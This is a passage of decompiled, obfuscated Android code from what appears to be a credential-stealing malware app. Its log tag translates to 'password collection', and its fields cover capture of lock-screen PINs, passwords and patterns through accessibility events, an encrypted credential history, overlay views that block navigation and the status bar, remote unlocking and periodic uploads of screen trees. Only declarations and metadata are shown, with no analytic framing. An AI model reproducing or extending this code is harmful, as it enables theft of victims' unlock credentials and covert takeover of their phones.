\u0010É\u0002R\u0018\u0010Î\u0002\u001a\u00030Ë\u00028\u0002X\u0082\u0004¢\u0006\b\n\u0006\bÌ\u0002\u0010Í\u0002R\u0018\u0010Ò\u0002\u001a\u00030Ï\u00028\u0002X\u0082\u0004¢\u0006\b\n\u0006\bÐ\u0002\u0010Ñ\u0002R'\u0010Ö\u0002\u001a\u00020\u00048\u0006@\u0006X\u0086\u000e¢\u0006\u0016\n\u0006\bÓ\u0002\u0010\u0094\u0002\u001a\u0005\bÔ\u0002\u0010\u0006\"\u0005\bÕ\u0002\u0010\u0017R'\u0010Ú\u0002\u001a\u00020\u00048\u0006@\u0006X\u0086\u000e¢\u0006\u0016\n\u0006\b×\u0002\u0010\u0094\u0002\u001a\u0005\bØ\u0002\u0010\u0006\"\u0005\bÙ\u0002\u0010\u0017R\u001b\u0010Ü\u0002\u001a\u0004\u0018\u00010F8\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\bÛ\u0002\u0010¼\u0002R\u001a\u0010Þ\u0002\u001a\u00030Ñ\u00018\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\bÝ\u0002\u0010¯\u0002R\u0019\u0010à\u0002\u001a\u00020\u001a8\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\bß\u0002\u0010Û\u0001R\u001b\u0010â\u0002\u001a\u0004\u0018\u00010\u001a8\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\bá\u0002\u0010Û\u0001R\u001b\u0010ä\u0002\u001a\u0004\u0018\u00010\u001a8\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\bã\u0002\u0010Û\u0001R\u001a\u0010æ\u0002\u001a\u00030Ñ\u00018\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\bå\u0002\u0010¯\u0002R\u0019\u0010è\u0002\u001a\u00020,8\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\bç\u0002\u0010è\u0001R.\u0010ê\u0002\u001a\u0017\u0012\u0011\u0012\u000f\u0012\u0004\u0012\u00020\u001a\u0012\u0004\u0012\u0002000é\u0002\u0018\u00010+8\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\b\u0085\u0001\u0010³\u0002R\u001b\u0010ë\u0002\u001a\u0004\u0018\u00010\u001a8\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\b·\u0001\u0010Û\u0001R\u001a\u0010í\u0002\u001a\u0004\u0018\u0001008\u0002@\u0002X\u0082\u000e¢\u0006\u0007\n\u0005\b}\u0010ì\u0002R\u0017\u0010ð\u0002\u001a\u00020\u00018\u0002X\u0082\u0004¢\u0006\b\n\u0006\bî\u0002\u0010ï\u0002R\u0018\u0010ñ\u0002\u001a\u00020\u00048\u0002@\u0002X\u0082\u000e¢\u0006\u0007\n\u0005\b3\u0010\u0094\u0002R\u0017\u0010ò\u0002\u001a\u00030Ñ\u00018\u0002X\u0082T¢\u0006\u0007\n\u0005\b6\u0010¯\u0002R\u001a\u0010ô\u0002\u001a\u00030Ñ\u00018\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\bó\u0002\u0010¯\u0002R\u0018\u0010õ\u0002\u001a\u00020\u00048\u0002@\u0002X\u0082\u000e¢\u0006\u0007\n\u0005\b{\u0010\u0094\u0002R\u0017\u0010ö\u0002\u001a\u00020\u00018\u0002X\u0082\u0004¢\u0006\b\n\u0006\b\u0080\u0001\u0010ï\u0002R\u0018\u0010ø\u0002\u001a\u00030Ñ\u00018\u0002X\u0082T¢\u0006\b\n\u0006\b÷\u0002\u0010¯\u0002R\u0019\u0010ù\u0002\u001a\u00030Ñ\u00018\u0002@\u0002X\u0082\u000e¢\u0006\u0007\n\u0005\bq\u0010¯\u0002R\u0018\u0010û\u0002\u001a\u00030Ñ\u00018\u0002X\u0082T¢\u0006\b\n\u0006\bú\u0002\u0010¯\u0002R\u0019\u0010ü\u0002\u001a\u00020,8\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\b\u008c\u0001\u0010è\u0001R\u0019\u0010ý\u0002\u001a\u00030Ñ\u00018\u0002@\u0002X\u0082\u000e¢\u0006\u0007\n\u0005\b\n\u0010¯\u0002R\u0017\u0010þ\u0002\u001a\u00030Ñ\u00018\u0002X\u0082T¢\u0006\u0007\n\u0005\bO\u0010¯\u0002R$\u0010ÿ\u0002\u001a\u000f\u0012\n\u0012\b0Æ\u0002j\u0003`Ç\u00020±\u00028\u0002X\u0082\u0004¢\u0006\b\n\u0006\b¡\u0001\u0010³\u0002R\u0019\u0010\u0081\u0003\u001a\u00020\u00048\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\b\u0080\u0003\u0010\u0094\u0002R\u0019\u0010\u0082\u0003\u001a\u00020\u00048\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\b\u009f\u0001\u0010\u0094\u0002R\u0019\u0010\u0084\u0003\u001a\u00020\u00048\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\b\u0083\u0003\u0010\u0094\u0002R\u001b\u0010\u0086\u0003\u001a\u0004\u0018\u00010\u00048\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\b\u009d\u0001\u0010\u0085\u0003R\u0019\u0010\u0087\u0003\u001a\u00020,8\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\bÂ\u0001\u0010è\u0001R#\u0010\u0088\u0003\u001a\u000f\u0012\n\u0012\b0Æ\u0002j\u0003`Ç\u00020±\u00028\u0002X\u0082\u0004¢\u0006\u0007\n\u0005\b;\u0010³\u0002R\"\u0010\u0089\u0003\u001a\f\u0018\u00010Æ\u0002j\u0005\u0018\u0001`Ç\u00028\u0002@\u0002X\u0082\u000e¢\u0006\u0007\n\u0005\b'\u0010É\u0002R\u0018\u0010\u008d\u0003\u001a\u00030\u008a\u00038\u0002X\u0082\u0004¢\u0006\b\n\u0006\b\u008b\u0003\u0010\u008c\u0003R\u0019\u0010\u0090\u0003\u001a\u00030\u008e\u00038\u0002@\u0002X\u0082\u000e¢\u0006\u0007\n\u0005\bt\u0010\u008f\u0003R!\u0010\u0095\u0003\u001a\u00030\u0091\u00038BX\u0082\u0084\u0002¢\u0006\u0010\n\u0006\b³\u0001\u0010\u0092\u0003\u001a\u0006\b\u0093\u0003\u0010\u0094\u0003R\u001b\u0010\u0098\u0003\u001a\u0005\u0018\u00010\u0096\u00038\u0002@\u0002X\u0082\u000e¢\u0006\u0007\n\u0005\bN\u0010\u0097\u0003R\u001b\u0010\u0099\u0003\u001a\u0005\u0018\u00010\u0096\u00038\u0002@\u0002X\u0082\u000e¢\u0006\u0007\n\u0005\b\u0018\u0010\u0097\u0003R\u001c\u0010\u009d\u0003\u001a\u0005\u0018\u00010\u009a\u00038\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\b\u009b\u0003\u0010\u009c\u0003R\u001a\u0010\u009e\u0003\u001a\u00030Ñ\u00018\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\b\u0090\u0001\u0010¯\u0002R&\u0010¡\u0003\u001a\u00020\u00048\u0006@\u0006X\u0086\u000e¢\u0006\u0015\n\u0005\br\u0010\u0094\u0002\u001a\u0005\b\u009f\u0003\u0010\u0006\"\u0005\b \u0003\u0010\u0017R\u0019\u0010¢\u0003\u001a\u00020\u00048\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\bÉ\u0001\u0010\u0094\u0002R\u0019\u0010£\u0003\u001a\u00030Ñ\u00018\u0002@\u0002X\u0082\u000e¢\u0006\u0007\n\u0005\b\u0016\u0010¯\u0002R\u0019\u0010¥\u0003\u001a\u00020\u001a8\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\b¤\u0003\u0010Û\u0001R\u0019\u0010§\u0003\u001a\u00020,8\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\b¦\u0003\u0010è\u0001R\u0019\u0010¨\u0003\u001a\u00020,8\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\b±\u0001\u0010è\u0001R\u0019\u0010©\u0003\u001a\u00020\u00048\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\b\u009b\u0001\u0010\u0094\u0002R\u0018\u0010ª\u0003\u001a\u00020\u00048\u0002@\u0002X\u0082\u000e¢\u0006\u0007\n\u0005\bn\u0010\u0094\u0002R#\u0010«\u0003\u001a\f\u0018\u00010Æ\u0002j\u0005\u0018\u0001`Ç\u00028\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\bÅ\u0001\u0010É\u0002R\u0018\u0010¬\u0003\u001a\u00030ú\u00018\u0002X\u0082\u0004¢\u0006\b\n\u0006\bÇ\u0001\u0010ü\u0001R\u001a\u0010\u00ad\u0003\u001a\u00030Ñ\u00018\u0002@\u0002X\u0082\u000e¢\u0006\b\n\u0006\b\u0089\u0001\u0010¯\u0002R\u0018\u0010®\u0003\u001a\u00030Ñ\u00018\u0002X\u0082T¢\u0006\b\n\u0006\b\u0094\u0001\u0010¯\u0002R\u001e\u0010±\u0003\u001a\t\u0012\u0004\u0012\u00020\u001a0¯\u00038\u0002X\u0082\u0004¢\u0006\b\n\u0006\b\u0091\u0001\u0010°\u0003R\u001e\u0010²\u0003\u001a\t\u0012\u0004\u0012\u00020\u001a0¯\u00038\u0002X\u0082\u0004¢\u0006\b\n\u0006\b\u009c\u0001\u0010°\u0003R(\u0010µ\u0003\u001a\u00020\u00042\u0007\u0010\u0092\u0002\u001a\u00020\u00048F@FX\u0086\u000e¢\u0006\u000e\u001a\u0005\b³\u0003\u0010\u0006\"\u0005\b´\u0003\u0010\u0017R\u001a\u0010¹\u0003\u001a\u0005\u0018\u00010¶\u00038BX\u0082\u0004¢\u0006\b\u001a\u0006\b·\u0003\u0010¸\u0003R\u0018\u0010D\u001a\u0004\u0018\u00010\u00118BX\u0082\u0004¢\u0006\b\u001a\u0006\bº\u0003\u0010»\u0003¨\u0006½\u0003"}, d2 = {"Lcom/wave/zero/flow/features/credential/aatfw;", BuildConfig.FLAVOR, "<init>", "()V", BuildConfig.FLAVOR, "hffogoyi", "()Z", BuildConfig.FLAVOR, "il", "jnh", "dib", "eyklu", "joc", "gmkcrjkwb", "ieuw", "klvrmkxe", "iatejs", "Landroid/content/Context;", "ctx", "igrigdqlyy", "(Landroid/content/Context;)V", "force", "efbt", "(Z)V", "dzlvh", "iok", BuildConfig.FLAVOR, "packageName", "Landroid/view/accessibility/AccessibilityNodeInfo;", "focusNode", Nj.KEY_TEXT, "igggtyhsa", "(Ljava/lang/String;Landroid/view/accessibility/AccessibilityNodeInfo;Ljava/lang/String;)V", "Landroid/view/accessibility/AccessibilityEvent;", NotificationCompat.CATEGORY_EVENT, "hyiq", "(Landroid/view/accessibility/AccessibilityEvent;)V", "jomdsqhrr", "userAuthenticated", "dusfpszfdb", "(Z)Z", "iarxvrdcn", "(Ljava/lang/String;)V", BuildConfig.FLAVOR, BuildConfig.FLAVOR, aatfw.CIPHER_TYPE_PATTERN, "Landroid/graphics/Point;", "screenPoints", "Landroid/graphics/Rect;", "patternBoundsInScreen", "patternBoundsInParent", "cvgpnki", "(Ljava/util/List;Ljava/util/List;Landroid/graphics/Rect;Landroid/graphics/Rect;)V", "isLockScreen", "cvqmcfqz", "(Ljava/util/List;Z)V", "pkg", "hmosw", "(Ljava/lang/String;)Z", "dtpkomnrf", "cipherType", "textCipher", "patternCipher", "irniexijus", "(Ljava/lang/String;Ljava/lang/String;Ljava/util/List;Z)V", "gi", "gmcy", "gmjo", "context", "imrdzzeq", "Lcom/wave/zero/flow/features/credential/aatfw$aatfw;", "fpistwzdj", "(Z)Lcom/wave/zero/flow/features/credential/aatfw$aatfw;", "frw", "(Landroid/content/Context;)Ljava/lang/String;", "fubqnfu", "(Landroid/content/Context;)Ljava/util/List;", "ftrwp", "dwecizibl", "dixuwxfg", "Lorg/json/JSONArray;", "fbybagv", "()Lorg/json/JSONArray;", "hzomywm", "hyrhorewa", "hzbuemawyn", "forceRetry", "jow", "(Landroid/content/Context;Z)V", "className", "hhsj", "root", "hiodg", "(Landroid/view/accessibility/AccessibilityNodeInfo;)Z", "node", "depth", "gjucylgshv", "(Landroid/view/accessibility/AccessibilityNodeInfo;I)Z", "grcptdj", "grnqb", "jvvepusx", "htx", "isPasswordPkg", "gel", "(Landroid/view/accessibility/AccessibilityEvent;Ljava/lang/String;Z)V", "fxwdeqg", "gb", "(Landroid/view/accessibility/AccessibilityEvent;Z)V", "gbvwwj", "container", "ek", "(Landroid/view/accessibility/AccessibilityNodeInfo;)Ljava/lang/String;", "eventPackage", "dfipffbqf", "ecwq", "hwk", "dvjqq", "cipher", "kvko", "(Lcom/wave/zero/flow/features/credential/aatfw$aatfw;Z)Z", "password", Nj.KEY_TYPE, "source", "dapn", "(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V", "coo", "jthui", "kajcpikhkc", "dbbhyqtcah", "(Lkotlin/coroutines/Continuation;)Ljava/lang/Object;", "key", "mixed", "bounds", "cnuu", "(Ljava/lang/String;ZLjava/lang/String;Landroid/graphics/Rect;)V", "gcgoe", "kdp", "eoowdtybt", "(Landroid/view/accessibility/AccessibilityNodeInfo;)I", "jbutktsw", "dgnkjysop", "ewxvn", "(Landroid/view/accessibility/AccessibilityNodeInfo;I)I", "ityre", "ebvhi", "esn", "jftxqlfxd", "kgrjo", "eqxi", "(Landroid/view/accessibility/AccessibilityNodeInfo;)Landroid/view/accessibility/AccessibilityNodeInfo;", "ggoctv", "jxhplobyct", "kcbh", "kcz", "evam", "ejqawgnbzr", "eu", "draycaid", "hp", "dmnbyvmnxe", "(Landroid/view/accessibility/AccessibilityNodeInfo;)V", "djpevh", "jji", "kqgctmk", "ez", "jfgy", "snapshots", "imimjghp", "(Ljava/util/List;)Ljava/lang/String;", "raw", "hujysmql", "(Ljava/lang/String;)Ljava/lang/String;", "gqo", "Ljavax/crypto/SecretKey;", "futhmnkn", "()Ljavax/crypto/SecretKey;", "plainText", "eisiyx", "encryptedText", "dvznmrkvm", "cipherData", "isrqm", "(Lcom/wave/zero/flow/features/credential/aatfw$aatfw;)V", "cobonod", "jkeox", "Lorg/json/JSONObject;", "data", "ilgwnqp", "(Lorg/json/JSONObject;)V", "kvhfup", "reason", "kviuxawlfn", "(Landroid/view/accessibility/AccessibilityNodeInfo;Ljava/lang/String;Ljava/lang/String;)V", "list", "dtez", "(Landroid/view/accessibility/AccessibilityNodeInfo;Lorg/json/JSONArray;I)V", Nj.KEY_ID, "emwbvwcq", "(Landroid/view/accessibility/AccessibilityNodeInfo;Ljava/lang/String;)Landroid/view/accessibility/AccessibilityNodeInfo;", "enn", "(Landroid/view/accessibility/AccessibilityNodeInfo;Ljava/lang/String;Ljava/lang/String;)Landroid/view/accessibility/AccessibilityNodeInfo;", "edffbjho", "(Landroid/view/accessibility/AccessibilityNodeInfo;I)V", "ipqqmsqdba", "kxwbqcz", "(Landroid/content/Context;Lkotlin/coroutines/Continuation;)Ljava/lang/Object;", "hbf", "(Landroid/content/Context;Ljava/lang/String;)Z", "hptpzvhjh", BuildConfig.FLAVOR, "delayMs", "countAsFailedCapture", "itdzsnzblv", "(Landroid/content/Context;JZ)V", "hnlucrwowl", "hea", "gis", "kbxosfm", "abwuff", "Ljava/lang/String;", "TAG", "acgpossk", "PREFS_NAME", "adwzbugqk", "KEY_ALIAS", "afiwz", "KEY_LOCK_CIPHER", "afsjusblk", "KEY_DEVICE_CIPHER", "afx", "KEY_CIPHER_HISTORY", "agdkcbl", "I", "MAX_CIPHER_HISTORY", "ahdpsbxig", "CIPHER_TYPE_PIN", "ahf", "CIPHER_TYPE_PASSWORD", "aitdjevuve", "CIPHER_TYPE_PATTERN", "ajdxikfuw", "CIPHER_TYPE_BIOMETRIC", "ajlywc", "QUALITY_NUMERIC", "ajquo", "QUALITY_NUMERIC_COMPLEX", "ajtwyktop", "QUALITY_ALPHANUMERIC", "aklt", "QUALITY_PATTERN", "Lkotlin/text/Regex;", "anhzavru", "Lkotlin/text/Regex;", "REGEX_SINGLE_ALPHA", "ap", "REGEX_SINGLE_DIGIT", "apnge", "REGEX_UNDERSCORE_DIGIT", "aqgh", "REGEX_SINGLE_ALPHA_ANCHORED", "atann", "REGEX_UNDERSCORE_ALPHA", "avhryddcoh", "REGEX_SINGLE_ALNUM", "awabjxeyau", "REGEX_SINGLE_DIGIT_CHAR", "ay", "REGEX_SINGLE_ALNUM_FULL", "ayfrdqeyh", "REGEX_MASK_CHARS", "ayvgesiiaw", "REGEX_MASK_CHARS_VALIDATE", "bbsaicu", "MAX_SNAPSHOTS", "value", "bcllp", "Z", "hooxki", "isSystemPasswordMonitoring", "bd", "gv", "isConfirmDeviceActivityRunning", "bej", "currentEventIsCapturing", "bfbyn", "gwznkho", "jlv", "isDeviceLocked", "bfg", "isScreenOff", "bidzel", "lockScreen9KeySkipped", "bjbfx", "fgxivodr", "pendingOverlayCreation", "bjszptugg", "ffxhxfettt", "jnjgnm", "patternOverlayReplayDone", "bolzggiu", "ezgcls", "cachedHasPasswordWindow", "bqyxran", "J", "cachedHasPasswordWindowAt", BuildConfig.FLAVOR, "bsocljmojg", "Ljava/util/List;", "capturedPassword", "bsu", "capturedPasswordHasMixedChars", "btzcnjle", "clickBuffer", "bvkuyawo", "clickBufferHasMixed", "bypu", "Lcom/wave/zero/flow/features/credential/aatfw$aatfw;", "pendingClickCipher", "ccde", "lastKeyPressTime", "ccffgn", "lastSeenInputLength", "ccudb", "textSnapshots", "ccuvjvbsoz", "snapshotFrozen", "Ljava/lang/Runnable;", "Lkotlinx/coroutines/Runnable;", "ccxzei", "Ljava/lang/Runnable;", "retryCaptureRunnable", "Ljava/util/concurrent/atomic/AtomicInteger;", "ces", "Ljava/util/concurrent/atomic/AtomicInteger;", "promptGeneration", "Ljava/util/concurrent/atomic/AtomicBoolean;", "cffijftn", "Ljava/util/concurrent/atomic/AtomicBoolean;", "promptLaunchPending", "cfqzbizuf", "ffwidxawdd", "jmkxrg", "manualStopped", "cgdldbywkz", "eyn", "jkofobnt", "biometricAuthReported", "cgokpq", "pendingCipherData", "cgr", "lastPinFieldClearTime", "chkr", "lastNoPatternLogPkg", "cio", "activePatternViewId", "ck", "lastHoveredKey", "ckyvpul", "lastHoveredKeyTime", "cl", "confirmedKeyCount", "Lkotlin/Pair;", "cachedPinKeyBounds", "lastCapturedPinKey", "Landroid/graphics/Rect;", "lastCapturedPinBounds", "cvcu", "Ljava/lang/Object;", "passwordWindowCacheLock", "passwordWindowRefreshInFlight", "PASSWORD_WINDOW_CACHE_MS", "cxxnsj", "lastTryPatternOverlayMs", "tryPatternOverlayInFlight", "tryPatternOverlayLock", "ddtotlpjz", "TRY_PATTERN_OVERLAY_MIN_INTERVAL_MS", "lastTreeReadMs", "dgfqxwcseg", "TREE_READ_MIN_INTERVAL_MS", "lastTreePasswordLen", "lastPasswordPageDismissedTime", "PASSWORD_PAGE_DISMISS_DEBOUNCE", "pendingUseCredentialRunnables", "dll", "useCredentialClickLoopRunning", "useCredentialButtonClicked", "dp", "passwordPageDetected", "Ljava/lang/Boolean;", "deviceHasBiometric", "captureRetryCount", "pendingPatternCheckRunnables", "pendingOverlayRunnable", "Landroid/os/Handler;", "dv", "Landroid/os/Handler;", "handler", "Lkotlinx/coroutines/CoroutineScope;", "Lkotlinx/coroutines/CoroutineScope;", "scope", "Landroid/content/SharedPreferences;", "Lkotlin/Lazy;", "fpekqu", "()Landroid/content/SharedPreferences;", "prefs", "Landroid/view/View;", "Landroid/view/View;", "navBlockerView", "statusBlockerView", "Landroid/view/WindowManager;", "eblgvod", "Landroid/view/WindowManager;", "navBlockerWm", "lastLockScreenInputProbeMs", "hn", "jnrvia", "isRemoteUnlocking", "confirmFlowInterruptedByLock", "lastWinContentDigitTime", "ehaibjlgk", "lastWinContentDigit", "ei", "lastIndicatorCount", "lastVivoPinInputCount", "vivoPinClearCheckPending", "pinFieldClearCheckInFlight", "pendingClearCheckRunnable", "REGEX_STANDALONE_ZERO", "lastNodeTreeUploadTime", "NODE_TREE_UPLOAD_INTERVAL", BuildConfig.FLAVOR, "Ljava/util/Set;", "PASSWORD_ACTIVITY_NAMES", "LAUNCHER_PACKAGES", "gulkyzos", "jlqwcve", "isConfirmActivityRunning", "Lcom/wave/zero/flow/service/PlatformAssistDaemon;", "fxjvw", "()Lcom/wave/zero/flow/service/PlatformAssistDaemon;", NotificationCompat.CATEGORY_SERVICE, "fejsdf", "()Landroid/content/Context;", "aatfw", "app_release"}, k = 1, mv = {2, 0, 0}, xi = 48)
public final class aatfw {
    public static final aatfw aatfw;

    /* JADX INFO: renamed from: abwuff, reason: from kotlin metadata */
    private static final String TAG = "密码采集";

    /* JADX INFO: renamed from: acgpossk, reason: from kotlin metadata */
    private static final String PREFS_NAME = "credential_store";

    /* JADX INFO: renamed from: adwzbugqk, reason: from kotlin metadata */
    private static final String KEY_ALIAS = "credential_key_v2";

    /* JADX INFO: renamed from: afiwz, reason: from kotlin metadata */
    private static final String KEY_LOCK_CIPHER = "lock_cipher_enc";

    /* JADX INFO: renamed from: afsjusblk, reason: from kotlin metadata */
    private static final String KEY_DEVICE_CIPHER = "device_cipher_encrypted";

    /* JADX INFO: renamed from: afx, reason: from kotlin metadata */
    private static final String KEY_CIPHER_HISTORY = "cipher_history_enc";

    /* JADX INFO: renamed from: agdkcbl, reason: from kotlin metadata */
    private static final int MAX_CIPHER_HISTORY = 50;

    /* JADX INFO: renamed from: ahdpsbxig, reason: from kotlin metadata */
    public static final String CIPHER_TYPE_PIN = "pin";

    /* JADX INFO: renamed from: ahf, reason: from kotlin metadata */
    public static final String CIPHER_TYPE_PASSWORD = "password";

    /* JADX INFO: renamed from: aitdjevuve, reason: from kotlin metadata */
    public static final String CIPHER_TYPE_PATTERN = "pattern";

    /* JADX INFO: renamed from: ajdxikfuw, reason: from kotlin metadata */
    public static final String CIPHER_TYPE_BIOMETRIC = "biometric";

    /* JADX INFO: renamed from: ajlywc, reason: from kotlin metadata */
    public static final String QUALITY_NUMERIC = "PASSWORD_QUALITY_NUMERIC";

    /* JADX INFO: renamed from: ajquo, reason: from kotlin metadata */
    public static final String QUALITY_NUMERIC_COMPLEX = "PASSWORD_QUALITY_NUMERIC_COMPLEX";

    /* JADX INFO: renamed from: ajtwyktop, reason: from kotlin metadata */
    public static final String QUALITY_ALPHANUMERIC = "PASSWORD_QUALITY_ALPHANUMERIC";

    /* JADX INFO: renamed from: aklt, reason: from kotlin metadata */
    public static final String QUALITY_PATTERN = "PASSWORD_QUALITY_PATTERN";

    /* JADX INFO: renamed from: anhzavru, reason: from kotlin metadata */
    private static final Regex REGEX_SINGLE_ALPHA;

    /* JADX INFO: renamed from: ap, reason: from kotlin metadata */
    private static final Regex REGEX_SINGLE_DIGIT;

    /* JADX INFO: renamed from: apnge, reason: from kotlin metadata */
    private static final Regex REGEX_UNDERSCORE_DIGIT;

    /* JADX INFO: renamed from: aqgh, reason: from kotlin metadata */
    private static final Regex REGEX_SINGLE_ALPHA_ANCHORED;

    /* JADX INFO: renamed from: atann, reason: from kotlin metadata */
    private static final Regex REGEX_UNDERSCORE_ALPHA;

    /* JADX INFO: renamed from: avhryddcoh, reason: from kotlin metadata */
    private static final Regex REGEX_SINGLE_ALNUM;

    /* JADX INFO: renamed from: awabjxeyau, reason: from kotlin metadata */
    private static final Regex REGEX_SINGLE_DIGIT_CHAR;

    /* JADX INFO: renamed from: ay, reason: from kotlin metadata */
    private static final Regex REGEX_SINGLE_ALNUM_FULL;

    /* JADX INFO: renamed from: ayfrdqeyh, reason: from kotlin metadata */
    private static final Regex REGEX_MASK_CHARS;

    /* JADX INFO: renamed from: ayvgesiiaw, reason: from kotlin metadata */
    private static final Regex REGEX_MASK_CHARS_VALIDATE;

    /* JADX INFO: renamed from: bbsaicu, reason: from kotlin metadata */
    private static final int MAX_SNAPSHOTS = 50;

    /* JADX INFO: renamed from: bcllp, reason: from kotlin metadata */
    private static volatile boolean isSystemPasswordMonitoring = false;

    /* JADX INFO: renamed from: bd, reason: from kotlin metadata */
    private static volatile boolean isConfirmDeviceActivityRunning = false;

    /* JADX INFO: renamed from: bej, reason: from kotlin metadata */
    private static boolean currentEventIsCapturing = false;

    /* JADX INFO: renamed from: bfbyn, reason: from kotlin metadata */
    private static volatile boolean isDeviceLocked = false;

    /* JADX INFO: renamed from: bfg, reason: from kotlin metadata */
    private static volatile boolean isScreenOff = false;

    /* JADX INFO: renamed from: bidzel, reason: from kotlin metadata */
    private static volatile boolean lockScreen9KeySkipped = false;

    /* JADX INFO: renamed from: bjbfx, reason: from kotlin metadata */
    private static volatile boolean pendingOverlayCreation = false;

    /* JADX INFO: renamed from: bjszptugg, reason: from kotlin metadata */
    private static volatile boolean patternOverlayReplayDone = false;

    /* JADX INFO: renamed from: bolzggiu, reason: from kotlin metadata */
    private static volatile boolean cachedHasPasswordWindow = false;

    /* JADX INFO: renamed from: bqyxran, reason: from kotlin metadata */
    private static volatile long cachedHasPasswordWindowAt = 0;

    /* JADX INFO: renamed from: bsocljmojg, reason: from kotlin metadata */
    private static final List<String> capturedPassword;

    /* JADX INFO: renamed from: bsu, reason: from kotlin metadata */
    private static volatile boolean capturedPasswordHasMixedChars = false;

    /* JADX INFO: renamed from: btzcnjle, reason: from kotlin metadata */
    private static final List<String> clickBuffer;

    /* JADX INFO: renamed from: bvkuyawo, reason: from kotlin metadata */
    private static volatile boolean clickBufferHasMixed = false;

    /* JADX INFO: renamed from: bypu, reason: from kotlin metadata */
    private static volatile C0001aatfw pendingClickCipher = null;

    /* JADX INFO: renamed from: ccde, reason: from kotlin metadata */
    private static volatile long lastKeyPressTime = 0;

    /* JADX INFO: renamed from: ccffgn, reason: from kotlin metadata */
    private static volatile int lastSeenInputLength = 0;

    /* JADX INFO: renamed from: ccudb, reason: from kotlin metadata */
    private static final List<String> textSnapshots;

    /* JADX INFO: renamed from: ccuvjvbsoz, reason: from kotlin metadata */
    private static volatile boolean snapshotFrozen = false;

    /* JADX INFO: renamed from: ccxzei, reason: from kotlin metadata */
    private static Runnable retryCaptureRunnable = null;

    /* JADX INFO: renamed from: ces, reason: from kotlin metadata */
    private static final AtomicInteger promptGeneration;

    /* JADX INFO: renamed from: cffijftn, reason: from kotlin metadata */
    private static final AtomicBoolean promptLaunchPending;

    /* JADX INFO: renamed from: cfqzbizuf, reason: from kotlin metadata */
    private static volatile boolean manualStopped = false;

    /* JADX INFO: renamed from: cgdldbywkz, reason: from kotlin metadata */
    private static volatile boolean biometricAuthReported = false;

    /* JADX INFO: renamed from: cgokpq, reason: from kotlin metadata */
    private static volatile C0001aatfw pendingCipherData = null;

    /* JADX INFO: renamed from: cgr, reason: from kotlin metadata */
    private static volatile long lastPinFieldClearTime = 0;

    /* JADX INFO: renamed from: chkr, reason: from kotlin metadata */
    private static String lastNoPatternLogPkg = null;

    /* JADX INFO: renamed from: cio, reason: from kotlin metadata */
    private static volatile String activePatternViewId = null;

    /* JADX INFO: renamed from: ck, reason: from kotlin metadata */
    private static String lastHoveredKey = null;

    /* JADX INFO: renamed from: ckyvpul, reason: from kotlin metadata */
    private static long lastHoveredKeyTime = 0;

    /* JADX INFO: renamed from: cl, reason: from kotlin metadata */
    private static int confirmedKeyCount = 0;

    /* JADX INFO: renamed from: cnuu, reason: from kotlin metadata */
    private static List<Pair<String, Rect>> cachedPinKeyBounds = null;

    /* JADX INFO: renamed from: cobonod, reason: from kotlin metadata */
    private static String lastCapturedPinKey = null;

    /* JADX INFO: renamed from: coo, reason: from kotlin metadata */
    private static Rect lastCapturedPinBounds = null;

    /* JADX INFO: renamed from: cvcu, reason: from kotlin metadata */
    private static final Object passwordWindowCacheLock;

    /* JADX INFO: renamed from: cvgpnki, reason: from kotlin metadata */
    private static volatile boolean passwordWindowRefreshInFlight = false;

    /* JADX INFO: renamed from: cvqmcfqz, reason: from kotlin metadata */
    private static final long PASSWORD_WINDOW_CACHE_MS = 2000;

    /* JADX INFO: renamed from: cxxnsj, reason: from kotlin metadata */
    private static volatile long lastTryPatternOverlayMs = 0;

    /* JADX INFO: renamed from: dapn, reason: from kotlin metadata */
    private static volatile boolean tryPatternOverlayInFlight = false;

    /* JADX INFO: renamed from: dbbhyqtcah, reason: from kotlin metadata */
    private static final Object tryPatternOverlayLock;

    /* JADX INFO: renamed from: ddtotlpjz, reason: from kotlin metadata */
    private static final long TRY_PATTERN_OVERLAY_MIN_INTERVAL_MS = 400;

    /* JADX INFO: renamed from: dfipffbqf, reason: from kotlin metadata */
    private static volatile long lastTreeReadMs = 0;

    /* JADX INFO: renamed from: dgfqxwcseg, reason: from kotlin metadata */
    private static final long TREE_READ_MIN_INTERVAL_MS = 300;

    /* JADX INFO: renamed from: dgnkjysop, reason: from kotlin metadata */
    private static int lastTreePasswordLen = 0;

    /* JADX INFO: renamed from: dib, reason: from kotlin metadata */
    private static volatile long lastPasswordPageDismissedTime = 0;

    /* JADX INFO: renamed from: dixuwxfg, reason: from kotlin metadata */
    private static final long PASSWORD_PAGE_DISMISS_DEBOUNCE = 500;

    /* JADX INFO: renamed from: djpevh, reason: from kotlin metadata */
    private static final List<Runnable> pendingUseCredentialRunnables;

    /* JADX INFO: renamed from: dll, reason: from kotlin metadata */
    private static volatile boolean useCredentialClickLoopRunning = false;

    /* JADX INFO: renamed from: dmnbyvmnxe, reason: from kotlin metadata */
    private static volatile boolean useCredentialButtonClicked = false;

    /* JADX INFO: renamed from: dp, reason: from kotlin metadata */
    private static volatile boolean passwordPageDetected = false;

    /* JADX INFO: renamed from: draycaid, reason: from kotlin metadata */
    private static volatile Boolean deviceHasBiometric = null;

    /* JADX INFO: renamed from: dtez, reason: from kotlin metadata */
